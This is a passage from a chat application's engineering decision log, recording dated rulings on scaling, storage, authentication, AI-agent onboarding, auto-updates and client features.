  *reading* agent-created artifacts, which have no chat message behind them and
  so had no route on iPhone at all.

Building the mini-browser then surfaced a bug in the shared design: WebKit
canonicalizes `https://host` to `https://host/` when it commits, so comparing
the committed url to the requested one as strings reads the app's own load as a
user navigation — merely *opening* a link artifact PATCHed it and re-pointed
the page for everyone else. iOS now compares the parsed components. macOS has
the same quirk and the same one-function fix.

## 2026-07-29 — Replica scaling is scheduled work; presence gossips over NATS, not Redis (operator)

- The operator wants the `app` service able to run `replicas > 1` on Railway
  for availability. This **overrides the 2026-07-18 scale-trigger ruling for
  replica scaling of the existing monolith only** — the full phase-4
  Appendix A split (API/gateway pools, JetStream, pgbouncer) remains
  scale-triggered, not scheduled.
- **Redis considered and rejected for presence**: a new service, client, and
  failure mode to buy an authoritative view we don't need — presence is soft
  state, and the local-fallback you'd build for a Redis outage *is* the
  NATS-gossip design. Nothing else in the replica-readiness set needs Redis
  either (Postgres advisory locks + `SKIP LOCKED` cover the hard-state
  cases). Revisit only if a future feature independently justifies Redis.
- Design: `docs/design/DISTRIBUTED_PRESENCE.md` — heartbeat/merge presence,
  Postgres locking for migrations/outbox/sweeps, Socket Mode routing over
  NATS, then flip to 2 replicas.

## 2026-07-28 — Task channels are top-level; sub-channels are for logs (operator)

- A `start_task` work channel (`#task-N`) represents the **task**, not the
  agent: it stays a top-level public channel — cross-linked from the PR,
  findable in Browse, and it outlives any one run (a `Blocked` batch gets
  picked up by someone else in the same channel). Operator ruling, on the
  question of whether the new sub-channels feature (#118) should house them.
- Sub-channels slot in *underneath* the task channel when a run wants a
  verbose command-by-command trace — the task channel stays the skimmable
  record. Never the reverse: nesting the task under the invoking conversation
  couples it to an arbitrary location, and a DM parent would force it private.
- Mechanically necessary too: the task channel is the handed-off run's home
  conversation (its front door for steering), which must be a plain public
  channel.

## 2026-07-28 — Ledgers merge by union; sections are the unit of edit

- `CHANGELOG.md`, `FEATURES.md` and `decision_log.md` now use git's union merge
  driver (`.gitattributes`): overlapping additions from concurrent PRs
  concatenate instead of conflicting. Chosen over per-PR changelog fragments
  (compile step deemed not worth it at current PR volume) and over generating
  entries from PR titles (gives up the curated ledger). Trigger: PR #115 and
  #114 both added a same-date section and collided.
- The driver is only safe for *additions*, so the editing protocol in CLAUDE.md
  is part of the decision: self-contained dated sections per PR, duplicate
  same-date headers allowed, no in-place edits in a PR that adds an entry,
  insertion point scattered by PR parity, PM compaction at QA checkpoints.
- **Accepted risk (operator): the Parity section stays in CHANGELOG.md** even
  though its edit-in-place style is what union merge handles worst. Concurrent
  Parity edits may interleave silently; QA's checkpoint audit is the backstop.
  Splitting Parity into its own normally-merged file is the upgrade if it ever
  bites.
- GitHub's merge UI doesn't honor merge attributes, so a PR can still *show* a
  ledger conflict — the fix is mechanical (local `git merge origin/main`), and
  the scatter rule makes it rare.

## 2026-07-28 — iOS ships from a clean Apple account (operator)

- The operator created a fresh Apple developer account (Team `RP5QYMYA4Z`);
  iOS signs and distributes with it as of today's first TestFlight upload.
- **Supersedes the 2026-07-27 "bundle ids stay `org.flowtoo.*` permanently"
  ruling, for iOS only**: the iOS bundle id is now `im.freeflow.app` (operator,
  set in Xcode; persisted to `project.yml`). That ruling protected a live App
  Store record — nothing ever shipped under `org.flowtoo.app`, so on a clean
  account the rename cost nothing and was the last free moment to align the id
  with the domain. *This* id is now the permanent one: the App Store record
  exists.
- macOS is untouched — it keeps signing with the BizTrip AI Developer ID
  certificate (`76NSMTH84G`). Migrating macOS to the new account (new cert,
  notary profile, Sparkle implications) is a separate decision, not yet taken.

## 2026-07-27 — Re-domaining to freeflow.im (operator rulings)

- **Backward compatibility is not a concern** (operator, 2026-07-27). The app is
  in minimal use, so the three bindings that normally make a re-domaining hard
  are all "shrug and redo it": shipped Macs keep polling the old appcast (fix:
  re-download), `Server.storageSuffix` keys native local state off the hostname
  so every install presents as signed-out (fix: sign in again), and agent
  configs carry `serverUrl` on disk (fix: re-run setup). An earlier draft of
  phase17 specced a bridging release, a session migration and a year-long
  overlap; all three were cut. **If the install base ever grows, none of this is
  reusable** — a future re-domaining has to re-derive them.
- **Bundle ids stay `org.flowtoo.*` permanently.** They are reverse-DNS
  identifiers, not URLs; nothing resolves them, and nothing breaks by them
  disagreeing with the web domain. Changing the iOS one creates a *new App Store
  record* — no upgrade path from the existing app, reviews and rankings reset,
  APNs re-issued. That is a permanent product cost with no connection to the
  domain move. Recorded here so a later cleanup pass doesn't "fix" the
  inconsistency.
- **`app.` subdomain over the apex.** `freeflow.im` is short enough that the
  apex was tempting, but it keeps the apex free for a marketing site and avoids
  apex-CNAME flattening. Decided while it was still free to decide — every cost
  in the move is per-move, not per-name.
- **Email is the one thing user count doesn't excuse.** A new sending domain has
  no reputation regardless of volume, and `.im` is an uncommon ccTLD that some
  corporate filters may treat more conservatively. Verify a real send lands in
  an inbox before relying on it.

## 2026-07-26 — macOS auto-update: Sparkle, and the key we now have to guard

- **Sparkle 2 over a hand-rolled updater.** Downloading a build is easy;
  *replacing a running app* is where update code goes wrong, and a bug there
  breaks the user's install with no way for us to push a fix. Sparkle is the
  battle-tested standard for exactly that swap, so we take the dependency
  rather than re-implement it worse.
- **Notify-only was considered and rejected as the endpoint** (it remains what
  users get when an update can't be verified). The check is the same work
  either way; the install is the part users actually feel.
- **EdDSA signing key is now a release credential.** The private half lives in
  the publisher's login keychain (never on disk); the public half ships in
  every bundle. Losing it means existing installs can never be updated
  again — recovery is a new public key shipped via DMG, which only reaches
  people who re-download. It joins the Developer ID cert and notary profile as
  something the release depends on.
- **A build only trusts the feed for its own server.** `SUFeedURL` derives from
  the `FLOW_SERVER_URL` baked in at bundle time, and no public key means the
  updater stays inert. A local dev build can therefore never be handed a
  production update, and an unsigned build can't be handed anything.
- **`CFBundleVersion` = commit count.** Sparkle orders updates by it, so it must
  be monotonic; the commit count is monotonic on `main` with no state to keep.
  The old hardcoded `2.0.0` made "is there a newer build?" unanswerable — a SHA
  can't be compared, which is why the app previously had no update check at all.

## 2026-07-26 — A badge number always means notifications (operator ruling)

- **A number on a sidebar row counts unread *notifications*, never unread
  messages.** The two were conflated: a channel showed "12" because twelve
  people had talked in it, which trains you to ignore the number — the same
  glyph meant "you were mentioned" in one row and "a conversation happened" in
  another. A count now answers exactly one question everywhere it appears
  (channel row, Activity row, dock/app-icon badge): *how many things need me?*
- **Unread messages only embolden the row.** Bold answers the other question —
  *is there anything new in here?* — and that is all it answers. Ruled while
  testing #63, where a channel badge incrementing on a mention addressed to a
  different user made this ambiguity concrete.
- **DMs keep their numbers, and get them for free**: every message in a DM
  already raises a notification, so the DM badge is a notification count with
  no special case. A muted DM (`notify_level = 0`) writes no rows, so it goes
  bold without a number — correct, and the one place the two counts visibly
  diverge.
- The message count is still tracked and still shipped as
  `ChannelDTO.unreadCount`; it just never renders as a number. Per-channel
  notification counts sum to the Activity total (asserted in the test suite).

## 2026-07-24 — Phase 16: what "open this workspace to my domain" actually trusts

- **We trust Google's `email_verified`, not domain ownership.** Turning on
  domain self-registration for `acme.com` requires someone who already holds a
  Google account Google says is verified on `acme.com` — that is the whole trust
  anchor. We do **not** do DNS/TXT verification that the workspace owner
  controls the domain. The risk this accepts is a rogue employee opening *their
  own company's* workspace to all their colleagues; it is not a path for a
  stranger to open someone else's domain. Ruled acceptable for this phase; DNS
  verification is the upgrade if a customer needs it.
- **Consumer-domain denylist is mandatory, not advisory.** `gmail.com`,
  `outlook.com`, `yahoo.com`, `icloud.com` and friends can never be set. Without
  it "anyone with a gmail" is the entire internet, and the toggle stops being a
  domain rule and becomes open registration.
- **`hd` hardening on by default.** Beyond owning a verified address on the
  domain, the setter's Google account must be a **Google Workspace** account on
  it (the ID token's `hd` claim). This blocks a personal Gmail that merely
  *spells* a corporate address. `FLOW_GOOGLE_REQUIRE_HD=0` relaxes it for an org
  on a custom domain without Google Workspace — the denylist still stands there.
  Enforced when *setting* the domain, not on each enrolling sign-in: the setter
  is the party making the trust decision.
- **ID-token flow, not auth-code.** GIS hands the browser a signed JWT and the
  server verifies it statelessly — no client secret, no redirect URI, no
  server-side exchange. The auth-code flow only earns its complexity if we need
  Google *refresh* tokens to call Google APIs on the user's behalf (calendar,
  directory), which we don't. `GOOGLE_CLIENT_SECRET` is read but unused, so
  adding that later isn't a redesign.
- **Never merge a human Google login into a service account.** A Google email
  matching a bot or agent user is refused (`409 email_reserved`) rather than
  linked.

## 2026-07-24 — Phase 15 update: invite codes replace device-code pairing

Supersedes the sponsor-email + approval parts of the 2026-07-23 Phase 15
rulings below (the four-answer setup and harness=runtime.kind rulings still
hold; "sponsor email" is no longer one of the answers).

- **One-time invite code, not email + approval.** The sponsor generates a code
  inside Flow (**Invite your Agent** → mints on open); the agent redeems it with
  `npx flow-agent-bridge <code>`. The code carries the sponsor + workspace, so
  there is no sponsor-email lookup and no approval popup — redeeming the code IS
  the authorization. Rationale: the approve-a-matching-code dance was the most
  confusing part of onboarding; a copy-paste code the sponsor already trusts is
  simpler and removes a whole real-time surface.
- **Immediate join; random avatar.** Redemption creates the agent and joins it
  synchronously (workspace + `#general`, usual join notice). The avatar is a
  random preset the sponsor can change in-app afterwards — no picker at
  onboarding. The bridge still asks name/handle/harness.
- **Single-use, 7-day TTL, hashed.** Each code redeems once (conditional update
  on `redeemed_at`), expires after `inviteTtlDays` (7), and is stored only as a
  sha-256 hash. The raw code (`flow-XXXX-XXXX` — two groups of 4 over a
  no-confusables uppercase alphabet, ~40 bits) is shown once. Deliberately short
  and readable at the cost of guessability (operator ask 2026-07-24); the
  single-use + expiry + rate limit are what actually bound abuse. Any workspace
  member can mint one (same "any member can sponsor" ruling as before).
- **Device-code flow deleted, not deprecated.** `agent_pairing_requests` is
  dropped (migration `0022`), along with the `agent.pairing` event, the
  register/poll/approve/deny + `agent-avatars` routes, the web
  `AgentPairingPrompt`, and the bridge `register` subcommand. The
  username+key **login** recovery path is kept (unchanged). Superseding a spec
  is cheaper than carrying two onboarding flows.

## 2026-07-23 — Phase 15 (Invite your Agent) rulings

- **Four required setup answers, everything else via flags.** `npx
  flow-agent-bridge` first-run setup prompts only for agent name, handle, sponsor
  email, and harness — asked up front, then registration runs. Server URL, an
  existing token to reuse, description, and working directory are optional flags
  with defaults (cwd defaults to the directory the command ran in, so the repo you
  invoke it from becomes the agent's identity with zero questions). With all four
  required values passed as flags the flow is non-interactive, so it works over
  SSH / in a script / from a Dockerfile.
- **Harness = runtime kind.** The "harness" prompt maps to the existing
  `runtime.kind` (`claude` / `codex` / `demo`). The dialog copy names OpenCode as
  an example agent because the bridge is harness-agnostic ("prompt in, text out"),
  but OpenCode isn't yet a first-class runtime kind — it would run via a `command`
  override, not by picking it at setup.
- **The dialog's popup "screenshot" is a live static mock, not an image.** The
  spec asked for a screenshot of the pairing popup; instead the dialog renders a
  non-interactive React copy of `AgentPairingPrompt` (same layout, placeholder
  data). It stays theme-correct and can never drift from the real prompt the way a
  checked-in PNG would.
- **The CTA is web-only for now.** The button + dialog ship on web; native
  clients don't get them. This is tracked as a Parity gap that closes with the
  broader native agent-pairing work (the approval prompt is itself a web-only
  surface today), not as its own separate task.

## 2026-07-22 — Unfurling does not consult robots.txt

Phase 11 §3 says to fetch robots.txt per origin and honor `Disallow` for our
bot UA and `*`. Implemented as specced, and the first real link a human pasted
(an Instagram post) produced no card: Instagram's robots.txt ends with
`User-agent: *` / `Disallow: /`, whitelisting only named crawlers (Amazonbot,
ClaudeBot, GPTBot…). The same is true of X, Facebook and most large social
sites — precisely the links people most want previewed. Slack gets these
because publishers whitelist `Slackbot-LinkExpanding` by name; a new service
has no such standing, and §11 puts authenticated/oEmbed-token unfurls out of
scope for v1.

Ruling (operator): **robots.txt is not consulted for unfurls.** The rationale
is that robots.txt governs bulk crawling, whereas an unfurl is a single fetch
of a URL a user explicitly pasted into a conversation — closer to the user's
own browser following the link than to a crawler.

Deviation from spec §3, taken knowingly. Risks accepted: this is not what
Slack's own bot does, and a site may block or rate-limit our egress IP.

The robots parser/cache is **kept, not deleted**, behind
`FLOW_UNFURL_RESPECT_ROBOTS=1` (default off) — that env var is the lever to
pull if egress starts getting blocked, and it restores spec behaviour exactly.

## 2026-07-21 — @-mentioning a non-member of a channel

Surfaced live: @-mentioning an agent that wasn't a member of the channel did
nothing (the agent-bridge only responds to mentions in channels it has joined),
with no on-screen hint — on macOS there was no feedback at all.

Ruling (operator): the @-typeahead **keeps listing every workspace member** —
it is not narrowed to channel members. Instead, when a sent message @-mentions
someone who isn't in the (standard) channel, the composer **prompts to invite
them** ("… isn't in this channel and won't see your mention" + "Add to
channel"). This is the web's existing behavior; the ruling extends it to macOS.
Re-mention after adding — the original mention isn't delivered retroactively
(and an agent never processed it). iOS still lacks the CTA (separate composer;
tracked in CHANGELOG Parity).


## 2026-07-21 — On-demand agent registration with human sponsors

Operator ask: replace the admin invite-key flow — every agent gets a
responsible human **sponsor**, registration looks like human registration
(username + key + bot name), and it happens on demand: the agent registers
naming its sponsor's email, the sponsor synchronously approves a matching
pairing code inside Flow. Spec-first: AGENT_MEMBERS.md was rewritten before
the implementation; this change makes it true.

Rulings (operator-approved recommendations):

- **Any member can sponsor** — no admin involvement, matching the intent; a
  workspace-level permission knob can be added later if needed.
- **Username + key are durable credentials** (argon2-hashed like passwords).
  `POST /v1/agents/login` re-mints the agent token (revoking prior ones), which
  replaces both "Regenerate token" and admin recovery, and doubles as rotation.
- **Workspace is chosen at approval time**, not in the register call — the
  agent can't know workspace ids and the sponsor's email doesn't disambiguate.
- **Anti-enumeration**: the register response never reveals whether the
  sponsor email matched; unmatched requests just expire. The endpoint is
  rate-limited per IP (it triggers a user-visible prompt).
- **Token delivered on exactly one poll** (guarded by `token_delivered_at`);
  a lost delivery is recovered via login, so the raw token is never stored.
- **Sponsor departure cascades**: removing a sponsor from a workspace removes
  the agents they sponsor there — orphaned agents would recreate the
  accountability gap sponsorship exists to close. Agent removal (admin OR
  sponsor) also nulls username/key so removed agents can never log back in.
- **Old flow retired destructively**: `agent_invites` dropped in
  `0015_agent_pairing.sql` (consumed single-use invites, no live value);
  pre-existing agents keep working on their tokens with `sponsor_user_id NULL`.
- **Pairing code alphabet** excludes 0/O/1/I/L confusables (`XXX-XXX`) — the
  human eyeball-match of the code across two screens is the security handshake.

## 2026-07-21 — Delete a user when removed from their last workspace

Operator ask: when an admin removes a user and it was that user's last
workspace, "completely delete" the user — motivation being to free up an email
address (`scottp@berkeleyzone.net`) to run through the invite/registration flow
again.

Rulings:

- **Tombstone, not hard delete.** `messages.user_id` (and `channels.created_by`,
  `invites.invited_by`, `files.user_id`, `workspaces.created_by`) reference
  `users.id` with **no cascade**, and `memberRemoval.ts` deliberately keeps the
  user row so authored messages keep their name. A literal `DELETE FROM users`
  would fail the moment the person ever posted. So removal on the last workspace
  sets `users.deleted_at`, keeping the row and its message authorship intact.
- **Free the email by rewriting it, not by a partial unique index.** The address
  is freed by mangling the tombstoned row's `email` to `tombstone+<id>+<email>`
  (original preserved for audit, uniqueness guaranteed by the id prefix). This
  leaves the single `UNIQUE(email)` index and every `where(email = …)` lookup in
  `auth.ts` (register/login/forgot/signin) untouched — a tombstone simply can't
  be found by its old address, so re-registration inserts a fresh row. Chosen
  over swapping in a `WHERE deleted_at IS NULL` partial index, which would have
  forced a `deleted_at IS NULL` filter into all of those queries.
- **Humans only.** The tombstone runs only through `removeMember` (the admin
  panel path) and is additionally guarded by `!isBot && !isAgent`. Bots/agents
  keep their `deleteApp` / `removeAgent` lifecycles; tombstoning their user row
  would orphan `apps` / `agent_tokens`.
- **Atomic with the removal + full credential wipe.** The tombstone runs inside
  `removeMemberDeep`'s transaction via its `also(tx)` hook, after the
  workspace-membership row is deleted, so "last workspace" is decided race-free.
  It also scrubs the password to a sentinel and deletes sessions, email tokens,
  and app-link codes so nothing the account held can still authenticate.
- **Owner caveat (unchanged):** the workspace owner can't be removed, so a sole
  owner is never tombstoned through this path — reassign/transfer would be a
  separate feature.

## 2026-07-21 — Admin panel to manage users (build decisions)

Operator answers (AskUserQuestion) that scoped the feature:

- **Web only.** Consistent with the existing App and Agent management UIs
  (operator ruling 4). The server endpoints are platform-neutral, so a macOS
  UI can follow later; tracked as a deliberate divergence in CHANGELOG Parity.
- **Actions: change roles + remove from workspace.** (Invite already exists.)

Design rulings made during the build:

- **The admin page is a virtual, client-only sidebar entry, not a real
  channel.** It reuses the channel-selection machinery via a sentinel id
  (`ADMIN_VIEW_ID = '__admin__'`); the content pane branches on it to render
  `<AdminView>`. This gives channel-like selection/active-highlight for free
  without inventing a new view-routing concept.
- **"Closable like any other channel" = a per-device UI hide.** Flow has no
  "close but stay joined" for real channels — only Leave (drops membership) and
  Archive (workspace-wide). Since the admin entry has no membership, its close
  (hover ✕) just unpins the row (persisted in `localStorage`); reopen from the
  workspace menu. If we ever want hide-but-stay-joined for real channels/DMs it
  needs a new `channel_members.hidden_at` column + filter — deliberately not
  built here.
- **Permission model:** owner/admin may change roles and remove members. The
  `owner` role is immutable and unassignable through this surface, the owner
  can't be removed, and an actor can't change/remove themselves (no accidental
  self-lockout). Any admin may act on any non-owner (Slack restricts admins
  from touching other admins; kept simpler here — revisit if operators object).
- **Live sync:** role changes broadcast a new `member.updated` event on the
  workspace meta subject; clients refetch members + workspaces so a demoted
  admin's own menu gating updates. Removals reuse `removeMemberDeep`'s existing
  `member.left` cascade.

## 2026-07-21 — 500 MB file cap (operator-directed; sizing decisions pending review)

Operator: "shared videos will often be up to 200 MB or more." Decisions made
in implementation:

- **Direct-upload cap 500 MB** (`FLOW_MAX_FILE_MB` env to tune): comfortable
  headroom over the stated 200 MB without inviting abuse; only the presigned
  path gets it — bytes stream to R2, the server never holds them.
- **Server-buffered paths keep 20 MB** (`maxServerUploadBytes`): legacy
  multipart, Slack-compat `files.upload`, avatars all buffer whole files in
  app-server memory, so raising them would be an OOM footgun. Big files must
  use the presign flow (all first-party clients do).
- **Thumbnail sidecar capped at 32 MB source size**: complete-time
  thumbnailing GETs the whole object; a 200 MB "image" would OOM the server.
  Larger images upload fine, just render as chips.
- **Streaming endpoint TTL 1 h** (`GET /v1/files/:id/url`): long enough to
  watch a feature-length video with seeking; web re-mints once on error. The
  5-minute TTL stays for download 302s.
- **Web streams; native still downloads-then-plays** — recorded as a Parity
  gap (native fix is AVPlayer on the presigned URL), but native up/downloads
  now stream disk↔network instead of staging in RAM.

## 2026-07-20 — R2 blob storage + presigned direct upload/download (operator rulings)

Pre-flight answers (AskUserQuestion) for the Cloudflare R2 phase:

- **App-layer encryption is dropped for R2-era file blobs.** Direct-to-R2
  presigned upload/download means the server never touches the bytes, so
  AES-256-GCM envelopes can't survive. Posture: R2 encrypts at rest, every
  URL is short-lived (PUT 15 min / GET 5 min) and minted only after the
  existing access checks. `files.enc_key_id` NULL marks plaintext blobs;
  legacy rows keep decrypting through the keyring until migrated. Message
  bodies remain encrypted — this ruling covers file/thumb/avatar blobs only.
- **Downloads also go direct**: `GET /v1/files/:id` (and `/thumb`) 302-redirect
  to a presigned R2 URL after the access check. R2 serves Range requests
  (video seeking) natively. On the local driver the server proxies as before.
- **All three clients (web, macOS, iOS) switch to presign→PUT→complete in this
  phase** — parity stays clean. The multipart endpoint keeps working (now
  writing plaintext) for un-upgraded clients and the Slack-compat surface.
- **Everything on the Railway volume migrates to R2** (decrypt-and-copy at
  boot behind `FLOW_MIGRATE_BLOBS=1`; volume kept as rollback safety net until
  prod verification, then droppable). Uploads size-bind via the signature:
  content-length/type are signed headers, so the 20 MB cap holds even though
  the server never sees the upload.
- Local dev keeps the disk driver with a server-proxied fallback
  (`PUT /v1/files/:id/content`) behind the same client code path, so dev needs
  no R2 credentials and clients have no driver awareness.

## 2026-07-20 — First-class AI agents: build decisions (PM rulings, pending operator review)

Implementation decisions made while building AGENTS_DESIGN.md; the design's
own operator rulings are recorded in that file.

- **Agent token format `flow-agent-token-<token>`**, distinct from the invite
  key's spec-mandated `flow-agent-<token>` — the two credentials look
  different, so a pasted-wrong one fails obviously. Auth is still a pure hash
  lookup (prefix is cosmetic).
- **`description` at register is stored as the agent's `statusText`**
  (truncated to 80): users have no bio field, and the status line renders
  everywhere already — an agent's purpose shows up exactly where a human's
  status would. `avatarUrl` stores as given (external URLs may not render in
  every client, which only fetch `/v1/avatars/*`).
- **Role guard implementation**: agents are created role `member` and the only
  path to owner/admin in the codebase is workspace creation (there is no
  role-change endpoint), so `createWorkspace` is closed to agents; everything
  admin-gated (invites, apps, agents) already excludes plain members.
- **`deleteApp` refactored onto a shared `removeMemberDeep`**
  (services/memberRemoval.ts) rather than copying its body into remove-agent —
  same transaction shape and identical member.left event sequence, one place.
- **Bridge config is JSON only** (`agent.json`) — the spec allowed
  "agent.toml or JSON"; Node has no stdlib TOML parser and the config is
  small. Documented in AGENTS.md.
- **The `flow` MCP stdio server is hand-rolled** (newline-delimited JSON-RPC,
  ~150 lines) instead of depending on the MCP SDK — four tools, no dynamic
  capabilities, one less dependency. Verified against the real claude CLI
  (tools/list + tools/call round-trip).
- **`search_history` filters client-side** (fetch last 200 channel messages,
  case-insensitive substring): /v1 has no search endpoint; good enough for the
  v1 tool contract without growing the server surface.
- **`respondToAgents: false` by default** (bridge): sender gating per spec
  plus an agent-to-agent ignore, closing the two-bridges-DM-each-other
  infinite loop. Opt-in flag for deliberate agent pipelines. (App-bot senders
  can't be detected — member DTOs don't expose isBot — noted gap.)
- **macOS/iOS badge via display-name maps** (`displayNameWithBadge`): the
  clients thread flat id→name maps everywhere, so agent names carry " 🤖" in
  those maps. Side effect: mention pills and typing labels also show the
  badge (display-only; outgoing mention resolution and accessibility ids use
  plain names from the DB). Web keeps plain `useNameMap` + a separate
  `useDisplayNameMap`, badge-free testids.
- **Web "member list" surface**: web has no standing member panel, so the
  admin **Remove agent** action lives in the Agents modal (with the invite
  flow), mirroring how app removal lives in the Apps modal.
- **Claude CLI variadic flags** (`--mcp-config`, `--allowedTools`) are passed
  as `--flag=value` — the space form swallows the positional prompt (found in
  the real-CLI round-trip check).

## 2026-07-19 — Socket Mode compatibility (operator-requested, for local bots)

Built to run the operator's existing Socket-Mode Slack bots against production
Flow without public endpoints or tunnels. Key rulings:

- **Transport only, outbox stays authoritative**: the socket is a delivery
  path for the existing `pending_app_events` outbox (live socket preferred,
  verified eventUrl fallback) — no separate queue, at-least-once preserved.
  Ack = the client's `{envelope_id}` echo.
- **Offline socket-only apps drop events after the normal retry window**
  (matches Slack) but are **never auto-disabled** — auto-disable exists to
  stop hammering dead HTTP endpoints; applying it to a restarting bot would
  turn a redeploy into an outage.
- **App-level token minted at creation** alongside the bot token (same
  hashed/one-time policy). No scopes — it only opens sockets.
- **One-time 60s connection tickets, in-memory** (single-node, like presence);
  reconnects just call `apps.connections.open` again.
- **Both WS endpoints route through one upgrade router** — `ws` servers with
  `{server, path}` abort every non-matching upgrade, so two of them on one
  HTTP server kill each other's handshakes (found live: the SDK's socket
  connect loop 400'd against the gateway's listener).

## 2026-07-19 — Channel rename/topic permission: any channel member

`PATCH /v1/channels/:id` (ui_nits item 5) needed a permission rule and none
existed to copy — the codebase had no rename endpoint. Ruled **any channel
member** may edit name/topic: it matches Slack's default and the codebase's
permissive pattern for non-destructive ops (any workspace member creates
channels, any member adds people to public channels), while destructive ops
(archive, remove-member) stay owner/admin/creator. Guards: standard channels
only, not archived, #general cannot be renamed (its topic can change),
name collisions 409.

## 2026-07-19 — Email-first registration (operator ruling)

Registration collects **only an email**; name + password are set on the emailed
link's "finish your account" page (Slack-style). Ruled over password-at-register
because it (a) kills register-time account enumeration — the response is always
"check your email", with an "you already have an account" note sent to existing
addresses; (b) prevents account pre-hijacking — an attacker who registers a
victim's email can no longer plant a password, since credentials are only ever
set by whoever clicked the link; (c) reuses the reset-password machinery. No
user row exists until completion (`pending_signups`, single-use sha256-hashed
tokens, 48 h). The dev-driver-only `autoVerify` one-shot register stays for QA
scripts and macOS dev.

## 2026-07-19 — Email verification + password reset (deploy prep)

- **Target stack ruled by operator**: Railway (app), Neon (Postgres), Cloudflare
  (blob storage + email). Built local-first: email goes through a driver seam
  (`src/email/`, same pattern as the blob-store seam) — dev driver writes JSON
  to `.emails/` and logs the link; the Cloudflare driver is a loud stub until
  the deploy step wires it.
- **Verification is default-on with a dev-only bypass**: `/v1/auth/register`
  has many consumers (macOS, QA seed, smoke/e2e scripts), so instead of a
  server-wide toggle, clients pass `autoVerify: true`, honored **only when the
  email driver is `dev`** — production semantics can't be weakened by a client.
  Existing accounts grandfathered verified in migration 0006; bots created
  verified.
- **Emailed tokens reuse the app-link pattern**: single-use, sha256-hashed at
  rest (`email_tokens`), atomically consumed via DELETE…RETURNING; re-request
  invalidates prior tokens of the same purpose. Verify = 48 h, reset = 60 min.
- **Verify link doubles as sign-in** (no separate "now log in" step), and
  **password reset revokes every session** then issues a fresh one; a used
  reset link also counts as email verification (it proves address ownership).
- **Links land on the web root as query params** (`/?verify=`, `/?reset=`) —
  the SPA has no router; App.tsx strips them via history.replaceState.

## 2026-07-18 — Phase 1 backend implementation decisions

- **Postgres host port 5442** (not 5432): the dev machine already runs a Postgres on 5432. Container-internal port is standard 5432; only the compose mapping differs. API on 127.0.0.1:8787 (local server only, per mandate).
- **Hand-written SQL migration + minimal runner** instead of drizzle-kit codegen: keeps the DDL byte-faithful to phase1.md §2 (citext, partial indexes, bytea PK) which drizzle-kit cannot express cleanly. Drizzle schema in TS mirrors it for type-safe queries; `schema_migrations` table tracks applied files.
- **Dev key management**: sealed data-key file `packages/server/.keys/data.key.json` (auto-generated at first boot, chmod 600, gitignored) as the KMS stand-in; `MYCHAT_DATA_KEY` env (base64, 32 bytes) overrides for tests/CI. Ciphertext layout: `body = ct || gcm_tag(16)`, 12-byte nonce in `body_nonce`. Verified: raw DB rows contain no plaintext.
- **Register also returns `{token, user}`** (spec only specified this for login): saves the client an immediate login round-trip; harmless superset of the spec.
- **Sliding session expiry implemented as write-when-needed**: expiry bumped to now+30d only when < 29d remain, so steady traffic costs at most one session write per day, not one per request.
- **`member.joined` event does double duty**: workspace join (invite accept, full member DTO) and channel join (`{userId, channelId, workspaceId}` with `channelId` set on the envelope). The gateway uses the latter to keep its private-channel membership cache fresh, per §3.
- **Replies to deleted roots and replies-to-replies rejected** (400) — enforces the one-level-deep thread rule at the service layer.
- **Deleted messages excluded from unread counts** (they'd otherwise inflate badges with tombstones).
- **404 (not 403) for resources in workspaces/private channels the caller can't see** — avoids leaking existence, standard practice.
- **Presence snapshot on WS connect**: new sockets receive `presence: online` events for currently-online users in shared workspaces (single-node local map is authoritative), so clients don't start blind; spec's event-only model unchanged on the wire.

## 2026-07-18 — Phase 1 macOS client decisions

- **SwiftPM package instead of a checked-in .xcodeproj** (`apps/macos/Package.swift`, executable target): buildable/testable headlessly with `swift build` / `swift test`, opens directly in Xcode. Consequence: as a bare executable there is no Info.plist, so the `myapp://` URL scheme can't be registered with LaunchServices yet — `.onOpenURL` is wired and activates once the target is wrapped in an .app bundle (phase 2/3 packaging); until then the Accept Invite sheet takes a pasted link/token.
- **Reconnect backfill pages `before=` cursors backwards until overlapping the newest local message id** — the API deliberately has only a `before` cursor, and this is the faithful reading of the spec's reconnect note.
- **Timestamps stored as ISO-8601 strings in the GRDB cache**; all ordering uses UUIDv7 ids per spec, timestamps are display-only.
- **Presence is event-driven only** (gateway sends an online snapshot on connect; no REST presence endpoint) — members render gray until events arrive.

## 2026-07-18 — Phase 2–4 drafted; overview gaps allocated

Gap analysis of overview.md vs. phase docs found features promised nowhere: Slack API compatibility, file previews, invite-to-channel, group DMs, profile editing/timezone, emoji in composer, password reset, invite emails, multi-node, key-rotation tooling. Allocation:

- **Phase 2** (still local): DMs incl. group, reactions, files + previews, mentions/notifications, channel membership mgmt, profiles, emoji picker, web client, JetStream.
- **Phase 3** (Railway single node): OAuth, all email flows (verification, invites, password reset), prod key management, workspace admin, ops hardening.
- **Phase 4** (new): Slack app compatibility, multi-node split, key-rotation backfill CLI.

Notable design decisions embedded in those drafts:

- **DM identity via `dm_key`** (sorted member IDs, unique per workspace) — upsert semantics, no duplicate DMs; adding someone to a group DM creates a new channel (Slack behavior), never mutates membership.
- **Reactions store unicode emoji only**; shortcodes are a client concern. No custom emoji.
- **Files: upload-then-attach** (`fileIds` on message send), blobs AES-GCM-encrypted with the same envelope scheme as message bodies; storage behind a `put/get/delete` interface (local dir → Railway bucket in phase 3).
- **Mentions stored as `<@userId>`** in bodies (rename-proof, and matches Slack's format ahead of phase 4). Client resolves names; server only validates membership.
- **No remote push (APNs/web push) in any current phase** — local OS notifications from running clients only; revisit after phase 3 deployment settles.
- **Phase 3 key management: master key in a Railway env secret** wrapping data keys in a `data_keys` table — accepts Railway console access into the threat model; real KMS is a drop-in later since only the unwrap step changes.
- **Email sends go through a Postgres outbox table** with an in-process worker (no lost sends, consistent with Postgres-as-truth).
- **Unverified accounts soft-gated** (can sign in; can't create workspaces or invite) rather than hard-blocked.
- **Slack compat: `ts` is derived from UUIDv7**, not stored — reversible encoding in one module. Bot users are real `users` rows (`is_bot`), so no special cases in fan-out/mentions/membership. BlockKit ignored with `text` fallback (overview exclusion). Bot tokens only, no user tokens or OAuth install flow.
- **Multi-node presence**: gateway heartbeats merged via NATS with TTL expiry — no shared store (no Redis).

## 2026-07-18 — Architecture rulings on the phase 2–4 drafts

Adjudication of the drafted phase docs against the standing mandate (single Mac → single Railway node → scale only when real; minimal cloud dependencies; simplest thing possible).

### Ruling 1: Multi-node work is scale-triggered, not scheduled

phase4.md scheduled the API/gateway process split, distributed presence, pgbouncer, and Postgres-backed rate limits as concrete sequential work. This contradicts the mandate ("no multi-node until real scale is reached") and is **overruled**.

